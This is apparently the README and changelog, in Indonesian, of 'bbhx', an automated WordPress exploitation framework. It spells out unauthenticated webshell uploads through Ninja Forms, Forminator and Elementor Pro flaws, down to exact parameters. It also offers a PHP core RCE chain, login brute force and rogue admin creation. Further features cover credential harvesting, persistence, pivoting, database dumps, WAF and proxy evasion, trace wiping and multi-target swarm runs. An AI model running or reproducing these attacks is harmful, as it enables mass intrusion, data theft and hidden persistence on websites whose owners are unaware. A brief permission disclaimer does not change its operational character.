- `acquire_shell()`: setelah plugin unauth lain, sebelum tahap login — blok `acf-extended` bikin admin baru; kredensialnya digabung ke antrian login (`$combos`), lalu `shell`/`cmd` jalan kayak biasa.
- `selftest` nambah cek: matching versi `acf-extended` (0.9.1.1 kena; 0.9.2/0.9.3 aman) dan parser `acfe_parse_nonce()` (ambil `nonce`+`acf_version` dari `acf.data`; `"nonce"` lain di halaman non-ACF di-skip; body kosong → null).

### v2.3.0 — modul Ninja Forms File Uploads (CVE-2026-0740)

- **Modul unauth baru** buat `ninja-forms-uploads` ≤ 3.3.26 (butuh plugin inti `ninja-forms` aktif; **gak butuh form / field upload beneran**):
  - Step 1: `POST wp-admin/admin-ajax.php` `action=nf_fu_get_new_nonce&field_id=<16 digit random 1-9>` → di ≤ 3.3.26 nonce dibikinin buat field_id sembarang (tanpa cek field/form) → `{"success":true,"data":{"nonce":"...","nonce_expiry":...}}`.
  - Step 2: `POST wp-admin/admin-ajax.php` multipart: `action=nf_fu_upload`, `nonce`, `form_id=<field_id>`, `field_id=<field_id>`, `image_jpg=<nama tujuan>` + file part `files-<field_id>` bernama **`image.jpg`** (tipe `image/jpeg`, isinya payload shell). Cek ekstensi cuma lihat nama `image.jpg` (lolos), lalu `_process()` lama pakai parameter POST `image_jpg` (slug dari nama file: `image.jpg` → `image_jpg`) mentah-mentah sebagai nama file tujuan `move_uploaded_file()`.
  - Vektor per versi (`nfu_vectors()`):
    - **≤ 3.3.24** — `image_jpg=../../../<shell>.php` → keluar dari `wp-content/uploads/ninja-forms/tmp/` ke `wp-content/<shell>.php` (traversal; jalan di Apache & nginx). Fallback `image_jpg=<shell>.php` → `wp-content/uploads/ninja-forms/tmp/<shell>.php`.
    - **3.3.25** — `sanitize_file_name()` blokir traversal; blacklist cuma 7 ekstensi → coba `image_jpg=<shell>.phtml` (lalu `.pht`) di folder `tmp/`.
    - **3.3.26** — blacklist 40 ekstensi (`.php`, `.phtml`, `.phar`, dll) tapi `.pht` belum masuk → coba `image_jpg=<shell>.pht` di `tmp/`.
    - **≥ 3.3.27** (termasuk 3.3.37) — whitelist nama tujuan + `get_new_nonce()` validasi field; modul langsung warning "sudah ditambal" dan skip.
  - Verifikasi: URL dicek `?bbhx=echo BBHX_OK`. Kalau file `.pht`/`.phtml` ke-upload tapi server gak map ekstensi itu ke PHP handler, tool bilang jujur "file ke-upload (HTTP 200) tapi TIDAK dieksekusi sbg PHP".
- `vuln_db()` nambah `ninja-forms-uploads` max `3.3.26` (CVE-2026-0740); `probe_plugin_files()` nambah `file-uploads.php`; deteksi versi dari `Stable tag` di `readme.txt`.
- `selftest` nambah cek: matching versi `ninja-forms-uploads` (3.3.26 kena; 3.3.27/3.3.37 aman), parser nonce `nfu_parse_nonce()` (JSON sukses / `success:false` / body `0`), dan `nfu_vectors()` per versi (3.3.24 traversal `.php`, 3.3.25 `.phtml`+`.pht`, 3.3.26 `.pht`, 3.3.27 kosong).

### v2.2.0 — modul Forminator (CVE-2026-15748)

- **Modul unauth baru** buat `forminator` ≤ 1.56.1:
  - Discovery: daftar halaman kandidat (REST `pages`/`posts`, fallback link homepage + sitemap) → parse form custom Forminator (`<form class="...forminator-custom-form..." data-form-id="...">`) → ambil `form_id`, `action`, `form_type`, `render_id`, `page_id`, `current_url`, `forminator_nonce`, field **Upload**, dan kandidat **carrier Select** (`select-N`).
  - Isian required lain (text/email/url/number/tanggal/dll) diisi dummy heuristic; **honeypot `input_N` sengaja di-skip** (gak dikirim). Nonce kalau gak ada di HTML diambil via `POST wp-admin/admin-ajax.php` `action=forminator_get_nonce&form_id=<id>`.
  - Eksploit: kirim multipart ke `wp-admin/admin-ajax.php` (`action=forminator_submit_form_custom-forms`) berisi **forged record di field Select**: `select-1[return]=1`, `select-1[name]=bbhxpwn`, `select-1[field_type]=upload`, `select-1[field_array][element_id]=bbhxpwn`, `file-type=single`, `upload-method=single`, `custom-files=1`, `filetypes[]=jpg`, `additional-type=ph(p)|text/x-php`, `use_library=1`. plus file dummy PNG di field Upload asli (biar `has_upload=true` dan field required lolos) + payload `.php` di field `bbhxpwn`.
  - Kenapa lolos: validasi ekstensi Forminator 1.56.1 pakai `wp_check_filetype()` dgn key regex `ph(p)` (dari `additional-type`) → `.php` cocok; blokir ekstensi asli (`explode('|')` vs `,`) belum ada di versi ini. `use_library=1` bikin file didaftarkan sebagai **attachment** (`wp_insert_attachment`) → URL dicari lewat REST media (`/?rest_route=/wp/v2/media&search=<basename>` atau `/wp-json/wp/v2/media`), filter nama `-<shell>.php`, lalu diverifikasi `?bbhx=echo BBHX_OK`.
  - Versi **1.56.2** (patched) → modul langsung warning "sudah ditambal" dan skip (gak buang request).
- **Deteksi versi Forminator** ambil dari heading changelog pertama di `readme.txt` (`= 1.56.1 (...)`), karena `Stable tag` di readme bisa basi (`1.56.0` padahal isi plugin 1.56.1).
- `selftest` nambah 2 cek: matching versi `forminator` (1.56.1 kena, 1.56.2 aman) + parser `forminator_parse_forms()` (form_id, carrier `select-1`, upload, dummy required, honeypot skip).

### v2.1.0 — modul PRO Elements / Elementor Pro (CVE-2026-32475)

- **Modul unauth baru** buat `pro-elements` & `elementor-pro` ≤ 4.2.1:
  - Cari halaman published (REST `pages` + `posts`, fallback link homepage + sitemap) → parse `<form class="elementor-form">` → ambil `post_id`, `form_id`, dan field `<input type="file" name="form_fields[...]">` yang **non-required**.
  - Eksploit: submit ke `wp-admin/admin-ajax.php` (`action=elementor_pro_forms_send_form`) dengan **2 file di field yang sama**: `[0]` file kosong (`filename=""`) + `[1]` payload. Bug di `modules/forms/fields/upload.php`: `if ( ! $required && UPLOAD_ERR_NO_FILE === $file['error'] ) return;` (harusnya `continue`) → payload index 1 gak pernah divalidasi tapi tetep di-move ke `wp-content/uploads/elementor/forms/<uniqid>.php`.
  - Nama file gak bisa dikontrol (`uniqid()`) → dicari lewat **timing brute-force**: `uniqid()` selalu terjadi *sebelum* response diterima, jadi tool probe kandidat nama file (`curl_multi`) mundur dari waktu response diterima; fallback melebar dari estimasi kalibrasi. Detail + biaya probe di [Modul unauth](#modul-unauth-tanpa-kredensial).
- **Deteksi versi plugin digeneralisasi**: fallback `changelog.txt` (heading versi pertama, mis. `#### 4.1.0 - 2026-05-26` / `= 4.4.4 - ...`). Sebelumnya cuma `revslider` yang punya fallback. Ini yg bikin `pro-elements` kebaca versinya walau `readme.txt`-nya 0 byte.
- **Deteksi plugin diperketat** di server yang nge-blok `.php` (nginx / WordOps): file penanda `.php` cuma dihitung "terpasang" kalau code 200 (403 = tidak conclusif), plus `probe_plugin_statics()` (readme / changelog / license / release_log).
- **Opsi baru**: `--pe-max`, `--pe-conc`, `--pe-time`, `--pe-alt` (coba ekstensi PHP alternatif di versi yang udah ditambal).
- `selftest` nambah: matching versi `pro-elements`/`elementor-pro` (4.2.1 kena, 4.2.2+ gak), parser form `pe_parse_forms()`, konversi timing ↔ nama file `pe_us_hex()`/`pe_hex_us()`.

### v2.0.0 — rename ke bbhx

- **Rename total ke `bbhx`** (biar gak bentrok sama tool lain yang udah pakai nama `php2shell`):
  - file utama `php2shell.php` → `bbhx.php`
  - parameter webshell `?p2s=` → `?bbhx=`; nama shell default `p2s.php` → `bbhx.php`
  - plugin zip upload `p2sshell/p2sshell.php` → `bbhxshell/bbhxshell.php`, header plugin `BBHX Shell`
  - prefix file temp/state `p2s_*` → `bbhx_*`; folder random `p2s<hex>` → `bbhx<hex>`
  - penanda verifikasi `P2S_OK` → `BBHX_OK`; konstanta `P2S_VERSION` → `BBHX_VERSION`
- `--json` key `tool` sekarang `{"name":"bbhx","version":"2.0.0"}`.
- **Breaking change**: shell lama (`p2s.php` / `?p2s=`) dan state/cookie lama (`p2s_*`) gak dipakai lagi. Hapus file temp lama, lalu jalanin `shell` / `cmd` lagi buat dapet shell baru.
- Metode tetap sama: semua modul unauth v1.1.0 + jalur kredensial (lihat [Kenapa bbhx?](#kenapa-bbhx)).

### v1.1.0

- **Modul unauth baru** (tanpa kredensial) untuk semua plugin di `vuln_db()`:
  - `simple-file-list` ≤ 4.2.2 — CVE-2020-36847 (upload `.png` → rename `.php`)
  - `revslider` ≤ 3.0.95 — CVE-2014-9735 (`update_plugin` zip upload)
  - `wp-symposium` ≤ 14.11 — CVE-2014-10021 (`UploadHandler` upload)
- **Koreksi `vuln_db()`**:
  - entri `simple-file-manager ≤ 2.4.1` dihapus (gak ada bukti vuln-nya) → diganti `simple-file-list ≤ 4.2.2`
  - `revslider` dikoreksi dari `≤ 6.7.99` → `≤ 3.0.95`
  - `wp-symposium-plugin ≤ 2.0` dikoreksi → `wp-symposium ≤ 14.11`
- Deteksi versi `revslider` tanpa `readme.txt` (ambil dari `release_log.txt` atau header `revslider.php`).
- `selftest` nambah cek zip revslider + sinkronisasi `vuln_db` ↔ daftar probe slug.
- Output `--json` nambah key `tool` (`{"name":"php2shell","version":"1.1.0"}` saat itu; sejak v2.0.0 jadi `{"name":"bbhx","version":"2.0.0"}`).
- Banner & `--help` nampilin versi.

### v1.0

- Rilis awal: `scan`, `vuln`, `enum`, `brute` (xmlrpc multicall + fallback wp-login), `shell`, `cmd`, `exploit`, `selftest`.
- Jalur unauth pertama: **elFinder / wp-file-manager ≤ 6.8** (CVE-2020-25213).
- Jalur berkredensial: REST media upload → plugin zip upload (`bbhxshell`) → theme editor → plugin editor.

---

## Requirement

- PHP **8.1+** CLI (dites di PHP 8.2.12) — **wajib**, semua action/exploit jalan di engine PHP
- Python **3.8+** (dites di 3.12.9) — **opsional**, cuma buat launcher/opening `bbhx.py` (stdlib saja, gak butuh `pip install`)
- Extension: `curl`, `openssl`, `zip`, `simplexml`
- OS: Windows / Linux / macOS
- Buat target: WordPress apa aja di lab/target yang lo punya izin

Cek cepat:

```bash
php -m | grep -Ei 'curl|openssl|zip|simplexml'      # Linux/macOS
php -m | findstr /i "curl openssl zip simplexml"    # Windows CMD
```

---

## Instalasi

Tool ini **gak butuh Composer / dependency eksternal** — PHP CLI + extension bawaan. Sejak v2.5.0=struktur multi-file: `bbhx.php` (entry) + folder `lib/` (module-module). **Jangan cuma copy `bbhx.php`** — folder `lib/` harus ikut.

```bash
git clone https://github.com/pratomobowo/bbh-xproject.git bbhx
cd bbhx
php bbhx.php --help
```

Atau copy **seluruh folder repo** (`bbhx.php` + `lib/`) ke mana aja lalu jalanin `php bbhx.php ...` dari dalem folder itu.

Sebelum dipakai di target beneran, cek tool-nya sehat:

```bash
php bbhx.php selftest
```

---

## Cara pakai cepat

```bash
php bbhx.php                                       # menu interaktif: pilih lane wp / php2shell
php bbhx.php wp -u <url-target> [action] [options] # lane WordPress
php bbhx.php php2shell -u <url-target> [options]   # lane PHP2SHELL (CVE-2026-109618/109619)
php bbhx.php -u <url-target> [action] [options]    # kompatibel lama (lane auto)

# hybrid: pembuka pakai Python (menu di Python -> diterusin ke engine PHP)
python bbhx.py                                     # menu interaktif Python
python bbhx.py wp                                  # menu lane wp
python bbhx.py wp -u <url-target> scan             # CLI langsung diterusin ke PHP
python bbhx.py selftest                            # 79 cek selftest engine PHP
python bbhx.py doctor                              # cek Python + PHP >= 8.1 + ekstensi + 64-bit
python bbhx.py wp -u http://target auto --dry-run  # scan + plan doang (aman)
python bbhx.py wp -u http://target auto --auto-full --auto-cleanup   # mode galak + bersih-bersih jejak
python bbhx.py wp -u http://target auto --shell-url http://target/s.php --auto-full --auto-wipe --no-fallback
python bbhx.py swarm -f targets.txt -a auto --workers 8 --jsonl hasil.jsonl   # multi-target paralel + resume
python bbhx.py swarm -f targets.txt --proxies proxies.txt --retries 2        # proxy pool rotasi + retry
python bbhx.py wp -u http://target auto --proxies proxies.txt --waf-retries 3 --waf-backoff 800 --json   # proxy pool + WAF adaptive di engine
python bbhx.py tty -u http://target --shell http://target/bbhx.php           # terminal interaktif lewat shell v4
python bbhx.py report hasil.jsonl -o report.html --title "Uji Keamanan"      # laporan HTML mandiri dari JSONL swarm (XSS-safe, rahasia dimask)
python tools/hybrid_regression.py                  # regression hybrid (50 cek: proxy/WAF/menu/swarm/post-exploit/auto/tty/report/GF+scanner)
```

Contoh `swarm` (runner multi-target di Python):

```bash
python bbhx.py swarm -f targets.txt -a auto --workers 8 --jsonl hasil.jsonl
python bbhx.py swarm -f targets.txt -a auto --resume --jsonl hasil.jsonl    # lanjut: skip target yg ok=true, retry yg gagal
python bbhx.py swarm -f targets.txt --lane php2shell --probe               # paksa lane php2shell (default probe)
python bbhx.py swarm -f targets.txt --proxies proxies.txt --retries 2 --jsonl hasil.jsonl
```

- `-f/--file` (satu target per baris, `#` komentar, boleh tanpa `http://`), `-u/--url`/argumen posisi (boleh berulang; didedupe + dinormalisasi), `-a/--action ACTION` (default `auto`).
- `--lane auto|wp|php2shell` (default `auto`): untuk action `auto`/`exploit`/`shell` jalanin `stack` dulu → WordPress terdeteksi = lane `wp`; bukan WP tapi PHP kena `CVE-2026-109618/109619` + web server Apache = lane `php2shell` (fallback ke `php2shell` juga kalau lane `wp` gagal pada target yang cocok); action lain (`scan`/`vuln`/`stack`/...) langsung lane `wp`. `--probe`, `--cmd`, `--fetch` diterusin ke `php2shell` (kalau `--cmd` dan `--fetch` dua-duanya gak diberi → otomatis `--probe`, non-destruktif).
- `-w/--workers N` (default 4), `--retries N` (default 1), `--attempt-timeout SEC` (default 300), `--timeout SEC`/`-U`/`-P`/`--auto-cmd`/`--only`/`--skip`/`--stealth`/`--delay`/`--jitter`/`--rate`/`--rotate-ua`/`--ua`/`--no-color`/`--quiet` diterusin ke engine (`-- ARGS...` buat argumen mentah).
- `--jsonl FILE`: satu baris JSON per target (`{target, lane, action, ok, exit, proxy, error, elapsed_ms, attempts, attempt_history, engine, stack_decision?, fallback_from?}`); `--resume` skip target yang sudah `ok=true` di file itu (append), yang gagal dicoba lagi.
- `--proxies FILE` / `--proxy URL`: proxy pool; target ke-i attempt ke-k pakai proxy `proxies[(i+k-1) % n]` (rotasi per target + per attempt).
- Ringkasan akhir: `diproses/ok/gagal/skip`, daftar shell URL, akun admin yang dibuat (`wpadmin`/`wp2shell`), target dengan hit vuln, dan rekap pemakaian proxy (`ok`/`gagal`/`attempt` per proxy). Exit 0 kalau semua target yang diproses ok (atau semua di-skip), 1 kalau ada yang gagal / argumen salah.

Contoh post-exploit (lane wp, butuh shell v4 — payload baru otomatis dipakai setelah `shell`/`upgrade`):

```bash
php bbhx.php wp -u <url> harvest                               # wp-config + DB hash/option + .env/.git/key/backup/log + env
php bbhx.php wp -u <url> privesc                               # sudo/SUID/caps/cron/docker/shadow/wp-config writable
php bbhx.php wp -u <url> pivot --hosts 10.0.0.5 --ports 80,443  # portscan loopback/gateway + banner + metadata cloud
php bbhx.php wp -u <url> persist --op mu,dropin,ini,cron       # mu-plugin + advanced-cache.php + .user.ini + cron (file asing gak ditimpa)
php bbhx.php wp -u <url> cleanup --force [--paths f1,f2]       # hapus persist + restore wp-config + user bbhx*/wp_svc* + komentar bbhx*
php bbhx.php wp -u <url> wipe --force                          # cleanup + hapus file shell sendiri
```

- Aksi shell v4 baru: `harvest`, `privesc`, `pivot`, `persist[&m=..][&f=..]`, `cleanup&confirm=1[&x=..]`, `wipe&confirm=1[&x=..]` (cleanup/wipe wajib `confirm=1`; CLI `--force` yang ngirim).
- `--op` = mode persist (default `mu,dropin,ini,cron`; `--dir PATH` = path mu-plugin custom), `--hosts`/`--ports`/`--no-meta` buat pivot, `--paths` = file ekstra yang dihapus cleanup/wipe. Mu-plugin custom (`persist --dir`) gak ketebak cleanup otomatis — masukin path-nya ke `--paths` kalau mau ikut dihapus.
- Hasil JSON seragam: `harvest`, `privesc`, `pivot`, `persist`, `cleanup`, `wipe` (masing-masing punya field `ok` + data; `cleanup`/`wipe` tanpa `--force` → exit 1).

Contoh `tty` (terminal interaktif Python lewat HTTP shell v4):

```bash
python bbhx.py tty -u http://target --shell http://target/bbhx.php   # atau tanpa --shell: ambil shell.url dari state
python bbhx.py tty -u http://target --cmd "whoami"                   # non-interaktif: satu command lalu keluar
```

- Builtin: `cd DIR` (persisten, `cd -`), `pwd`, `download REMOTE [LOCAL]`, `upload LOCAL [REMOTE_DIR]`, `history`, `clear`/`cls`, `help`, `exit`/`quit`, `reconnect`. Perintah lain dikirim mentah ke shell (`?bbhx=cmd&c=..&cwd=..`).
- History default `~/.bbhx_tty_history` (`--history FILE`, `''` = matiin), line editor raw pakai `msvcrt`/`termios` (fallback `input()` bila stdin bukan TTY atau `--no-raw`), retry koneksi `--retries`/`--timeout`, `--os auto|posix|win` buat resolve cwd.
- Shell URL: `--shell URL`, atau state engine `<temp>/bbhx_state_<md5(base)>.json` field `shell.url` (dibikin action `shell`/`upgrade`/`auto`); `--key` opsional.

- `action` default = `scan` (lane `wp`) / `php2shell` (lane `php2shell`).
- Tanpa argumen (atau cuma `--no-color`/`--debug`, atau cuma token lane `wp` / `php2shell`) → **menu interaktif**: banner → kotak `PILIH LANE` (`[1] WP` / `[2] PHP2SHELL`) → prompt URL → menu action (WP) atau mode `probe`/`exploit`/`blind` (PHP2SHELL) → prompt opsi → jalan.
- `--help` = bantuan umum (dua lane); `php bbhx.php wp --help` = bantuan lane WP; `php bbhx.php php2shell --help` = bantuan lane PHP2SHELL.
- Tanpa `http://` / `https://`, URL otomatis dikasih `http://`.
- `-u` wajib kecuali `selftest` / `--help` / menu interaktif.
- Lane gak bisa dicampur: `wp ... php2shell` atau action WP (`scan`) di lane `php2shell` ditolak (exit 1) dengan contoh yang benar. Bentuk lama `php bbhx.php -u URL php2shell ...` tetap jalan.
- `--json` = satu dokumen JSON seragam `{tool, ok, action, lane, target, error, elapsed_ms, http, ...data}` (selalu keluar walau action gagal/exit awal; `ok=false` → exit 1). `--proxy URL` + `--stealth`/`--delay`/`--jitter`/`--rate`/`--rotate-ua` buat request lewat `Http` (lane `wp`/`stack`; chain `php2shell` pakai socket mentah, proxy gak kepakai).

Alur paling umum (lane wp, full auto — scan sampai inject + command):

```bash
# 0) Satu perintah: scan -> plan -> inject (shell/admin/info) -> info -> whoami
php bbhx.php wp -u http://127.0.0.1:8080 auto

# 0a) Lihat rencana vektor dulu tanpa inject
php bbhx.php -u http://127.0.0.1:8080 auto --dry-run

# 0b) Batasi / lewati vektor tertentu, atau command pasca-shell
php bbhx.php -u http://127.0.0.1:8080 auto --only locateandfilter --auto-cmd "id"
php bbhx.php -u http://127.0.0.1:8080 auto --skip gravityforms,wp-rocket

# 1) Recon + cek vuln (manual)
php bbhx.php -u http://127.0.0.1:8080 scan

# 2a) Langsung cari shell TANPA kredensial (alias auto)
php bbhx.php -u http://127.0.0.1:8080 exploit

# 2b) Atau pakai kredensial yang udah lo punya
php bbhx.php -u http://127.0.0.1:8080 exploit -U admin -P admin123

# 3) Eksekusi command lewat shell yang udah didapat (cache)
php bbhx.php -u http://127.0.0.1:8080 cmd --cmd "whoami"

# 4) Lane PHP2SHELL (lab Docker php:8.4.26-apache): probe leak dulu, lalu full chain + proof
php bbhx.php php2shell -u http://127.0.0.1:18110 --probe
php bbhx.php php2shell -u http://127.0.0.1:18110 --cmd "id>/var/www/html/p1" --fetch /p1

# 5) Menu interaktif (tanpa argumen) — pilih lane [1] WP / [2] PHP2SHELL
php bbhx.php

# 6) Kompatibel lama (lane auto)
php bbhx.php -u http://127.0.0.1:8080 scan
php bbhx.php -u http://127.0.0.1:18110 php2shell --probe
```

---

## Actions

Semua action di tabel ini = lane `wp` (dipanggil lewat `php bbhx.php wp -u URL <action>` atau bentuk lama `php bbhx.php -u URL <action>`); action lane `php2shell` ada di baris `php2shell` (dipanggil `php bbhx.php php2shell -u URL ...`). `selftest` bisa dari lane mana aja.

| Action | Fungsi |
|---|---|
| `scan` | Recon lengkap (default): versi WP, plugin + versi, theme, user, uploads, cek umum (xmlrpc, wp-json, debug.log, backup config), blok **WP-FILE-MANAGER**, dan ringkasan hit `vuln_db()`. |
| `vuln` | Scan kerentanan aja: cocokkan plugin + tema + versi WP ke DB CVE bawaan + temuan umum. |
| `enum` | Enumerasi mendalam: plugin + versi, theme, user, uploads, blok **WP-FILE-MANAGER**. |
| `brute` | Brute force login via `xmlrpc.php` multicall (fallback `wp-login.php`). Butuh `-U` / `-P` (kalau gak diisi: user `admin` + password umum bawaan). |
| `shell` | Cari & pasang webshell: tema NasaTheme / plugin unauth dulu, kalau gagal baru login + upload/editor. |
| `cmd` | Jalanin command lewat webshell (dari cache state, `--shell-url`, atau cari shell baru otomatis); `--cwd DIR` buat working dir. |
| `panel` | Cek panel shell v4 (`?bbhx=panel&k=<key>`) hidup lalu cetak URL panel web ber-kunci (terminal, files, database, PHP, WordPress, info); kunci diambil dari `--key` / state. |
| `info` | Info server + `wp-config.php` lewat shell v4 (`?bbhx=info`): PHP/SAPI/OS, user, ekstensi, disable_functions, exec_engine, bypass, DB, WP version, versi shell. |
| `ls` | Listing folder remote (`--dir DIR`, default cwd shell) lewat shell v2/v3/v4. |
| `pull` | Download file remote ke lokal: `--remote PATH [--out FILE]`. |
| `push` | Upload file lokal ke remote (multipart): `--local FILE [--remote PATH]`. |
| `sql` | Query DB target via `wp-config.php` (`--sql "SELECT ..."`); SELECT dicetak tabel, exec → affected/insert_id. |
| `dump` | Dump database ke file SQL lokal lewat shell v4: `[--tables a,b] [--out FILE]` (default `bbhx_dump_<host>.sql`). |
| `wpadmin` | Bikin user WordPress (default administrator) lewat shell v4: `[--wp-user U] [--wp-pass P] [--wp-email E] [--wp-role R]`; tanpa opsi = kredensial acak. |
| `wpusers` | Daftar user WP + role (lewat shell v4 `wpusers`): id, login, email, roles, registered. |
| `wpuserdel` | Hapus user WP lewat shell v4: `--wp-user LOGIN` atau `--id N` `[--reassign ID]` (default konten ikut dihapus). |
| `wpplugins` | Daftar plugin WP + versi + status aktif (`get_plugins()`) lewat shell v4. |
| `wpplugin` | Aktif/nonaktif/hapus/upload plugin lewat shell v4: `--op activate\|deactivate\|delete\|upload` `[--plugin FILE]` `[--local ZIP]`. |
| `wpthemes` | Daftar theme WP + theme aktif lewat shell v4. |
| `wpposts` | Daftar post/page/media WP lewat shell v4: `[--type post\|page\|attachment\|any]` `[--status any]` `[--limit N]` `[--search Q]`. |
| `wppost` | Bikin/ubah/hapus post WP lewat shell v4: `--op create\|update\|delete` `[--id N]` `[--title T]` `[--content C\|--local FILE]` `[--status publish]` `[--type post]`. |
| `wpconfig` | Lihat/ubah define `wp-config.php` lewat shell v4: tanpa opsi = tampil; `--set NAMA=NILAI` (backup `.bbhx-bak` sekali); `--restore` (balikin dari backup). |
| `wpcli` | Jalanin WP-CLI di target lewat shell v4: `--cmd "plugin list"`. |
| `upgrade` | Upgrade shell lama di target (v1/v2/v3 → v4, atau `--force` tulis ulang v4 + kunci panel baru); fallback file baru kalau in-place gagal. |
| `stack` | **Lane core/PHP/web server** (read-only, tanpa plugin): fingerprint versi WP core + PHP + web server, lalu cocokkan ke DB stack (`vuln_db()['stack']`) — WP core CVE-2026-87902 / CVE-2026-119977 / baseline 7.1.5, PHP php2shell + batch Des 2026, nginx / Apache / LiteSpeed. Juga ikut jalan di `scan` & `vuln`. |
| `php2shell` | **Lane PHP2SHELL — Exploit CVE-2026-109618 / CVE-2026-109619** (unauth RCE PHP core, chain pure 9bie): gate versi PHP dari DB stack → pilih profil exact-build (cuma `php-8.4.26-mod-php-trixie-amd64`, Apache mod_php prefork) → pin worker → A1 (OOM chunked) → B1 (OOB leak `libphp`/`main`) → A2 → B2 (fake `zend_reference` + fake HashTable `pDestructor=zif_system`, `--cmd`) → bukti via `--fetch URL`. Opsi `--profile`, `--workers`, `--retries`, `--probe`, `--cmd`, `--fetch`, `--zif-offset/--dtor-offset/--htdata-offset`, `--force`. Cuma ada di lane `php2shell` (`php bbhx.php php2shell -u URL ...`); tanpa `--fetch` gak klaim sukses (blind); RCE terkonfirmasi di lab WSL Docker `php:8.4.26-apache` (lihat v3.9.1 / v3.10.0). |
| `auto` | **FULL AUTO**: `scan` → `plan` (vektor dari `vuln_db` + plugin + tema) → `inject` (tema NasaTheme + semua modul unauth / admin / reset / login + auto-inject `ics-calendar`) → `info` → `cmd` (`whoami` / `--auto-cmd`) → laporan tahap. Opsi: `--only a,b`, `--skip a,b`, `--dry-run`, `--auto-cmd CMD`. |
| `exploit` | Alias dari `auto` (scan + inject sekaligus). |
| `selftest` | Tes internal tool (gak butuh `-u`): version compare, parser multicall, lint shell & snippet, builder shell v4 (kunci + bypass + aksi WP + runtime 403/HTML/wpconfig), generator zip, sinkronisasi DB, plan auto, tema output, lane tema (hit/plan/zip NasaTheme). |

---

## Options

Token lane `wp` / `php2shell` boleh ditaruh sebelum atau sesudah opsi (mis. `php bbhx.php wp -u URL scan` = `php bbhx.php -u URL wp scan`); lihat bagian "Cara pakai cepat". Tanpa argumen / cuma `--no-color` / cuma token lane → menu interaktif.

| Option | Keterangan |
|---|---|
| `-u, --url URL` | Target WordPress (wajib kecuali `selftest`). Tanpa `http://` otomatis ditambahin. |
| `--path /blog` | Kalau WordPress gak di root domain. |
| `-U, --user U1,U2` | Username / list. Bisa juga `@file.txt` (1 baris 1 user). |
| `-P, --pass P1,P2` | Password / list. Bisa juga `@file.txt` (1 baris 1 pass, baris `#` diabaikan). |
| `--cmd CMD` | Command buat action `cmd`. |
| `--cwd DIR` | Working dir buat command (`cmd`). |
| `--sql QUERY` | Query SQL buat action `sql`. |
| `--dir DIR` | Folder remote buat action `ls` (default: cwd shell). |
| `--remote PATH` | Path file remote: sumber buat `pull`, tujuan buat `push`. |
| `--local FILE` | File lokal buat action `push`; sumber zip buat `wpplugin --op upload`; sumber konten buat `wppost` (`--content` gak diisi). |
| `--out FILE` | File lokal hasil `pull` (default: nama file remote) atau `dump` (default: `bbhx_dump_<host>.sql`). |
| `--tables a,b` | Subset tabel buat action `dump` (default: semua tabel). |
| `--key KEY` | Kunci panel shell v3/v4 (`k`) kalau gak ada di state (mis. pakai `--shell-url` tanpa state). |
| `--force` | Action `upgrade`: tulis ulang walau sudah v4 (kunci panel baru). Action `php2shell`: jalankan chain walau gate DB bilang versi PHP aman. |
| `--only a,b` | Action `auto`/`exploit`: cuma coba vektor slug ini (mis. `locateandfilter,ics-calendar`, `wp2shell`/`core`). |
| `--skip a,b` | Action `auto`/`exploit`: lewati vektor slug ini (mis. `gravityforms,wp-rocket`). |
| `--dry-run` | Action `auto`/`exploit`: scan + plan doang, gak kirim request inject. |
| `--auto-cmd CMD` | Action `auto`/`exploit`: command yang dijalanin otomatis setelah shell dapat (default `whoami`). |
| `--wp-user LOGIN` | Action `wpadmin`/`wpuserdel`: login user. |
| `--wp-pass PASS` | Action `wpadmin`: password (default acak 16 hex). |
| `--wp-email EMAIL` | Action `wpadmin`: email (default `<login>@<host>.local`). |
| `--wp-role ROLE` | Action `wpadmin`: role (default `administrator`). |
| `--op OP` | `wpplugin`: `activate\|deactivate\|delete\|upload`; `wppost`: `create\|update\|delete`. |
| `--plugin FILE` | `wpplugin`: file relatif terhadap `wp-content/plugins` (lihat `wpplugins`), mis. `hello.php`. |
| `--type T` | `wpposts`/`wppost`: post_type (`post\|page\|attachment\|any`; default `post`). |
| `--status S` | `wpposts`/`wppost`: status (default `wpposts`: `any`; `wppost create`: `publish`). |
| `--limit N` | `wpposts`: jumlah maks (default 50). |
| `--search Q` | `wpposts`: cari judul/konten. |
| `--title T` | `wppost`: judul. |
| `--content C` | `wppost`: konten (atau `--local FILE`). |
| `--id N` | `wppost` update/delete atau `wpuserdel`: ID. |
| `--reassign ID` | `wpuserdel`: pindahkan konten ke user ID (default konten ikut dihapus). |
| `--set NAMA=NILAI` | `wpconfig`: ganti/tambah `define()` (backup `.bbhx-bak` sekali). |
| `--restore` | `wpconfig`: balikin `wp-config.php` dari backup `.bbhx-bak`. |
| `--shell-name N` | Nama file webshell (default `bbhx.php`). |
| `--shell-url URL` | Paksa pakai shell tertentu (skip cache / pencarian). |
| `--timeout N` | Timeout HTTP per request, detik (default 20). |
| `--ua STRING` | Custom User-Agent (menang atas `--rotate-ua`). |
| `--proxy URL` | Kirim semua request target via proxy: `http://host:port`, `socks5://host:port`, `socks5h://`, `socks4://`, `socks4a://`, `https://`, boleh `http://user:pass@host:port`. `host:port` tanpa skema = `http://`. Boleh juga `--proxy @FILE` (baca pool dari file). Berlaku utk modul yang lewat `Http` (lane `wp`, `stack`, deteksi awal `php2shell`); chain php2shell (socket mentah) tidak lewat proxy. |
| `--proxies FILE` | File proxy pool (satu per baris, `#` komentar, duplikat dibuang, baris invalid dihitung). Rotasi round-robin antar proxy tiap request; proxy yang kena WAF/konek gagal di-cooldown lalu pindah ke berikutnya. |
| `--proxy-cooldown SEC` | Cooldown dasar proxy setelah kena WAF (default 60 dtk, berlipat per streak beruntun; konek gagal min 15 dtk). |
| `--waf-retries N` | Retry otomatis kalau respons kena WAF/challenge/429 (default 2; 0 = tanpa retry). |
| `--waf-backoff MS` | Backoff dasar retry WAF dalam ms (default 500; eksponensial + jitter + `Retry-After` maks 5 dtk). |
| `--stealth` | Preset stealth: `--delay 60` + `--jitter 300` + `--rotate-ua` + header browser (`Accept`, `Accept-Language`, `Upgrade-Insecure-Requests`). |
| `--delay MS` | Jeda tetap antar request HTTP dalam ms (default 0). |
| `--jitter MS` | Tambahan jeda acak `0..MS` ms tiap request (default 0). |
| `--rate N` | Batas maksimal `N` request/detik (min interval `1000/N` ms; 0 = off). |
| `--rotate-ua` | Ganti User-Agent acak dari pool 7 UA browser tiap request. |
| `--pe-max N` | Batas probe timing brute-force buat nyari nama file Elementor Forms (default `150000`). |
| `--pe-conc N` | Koneksi paralel saat probe timing (default `40`). |
| `--pe-time SEC` | Batas waktu total pencarian nama file via timing (default `180`). |
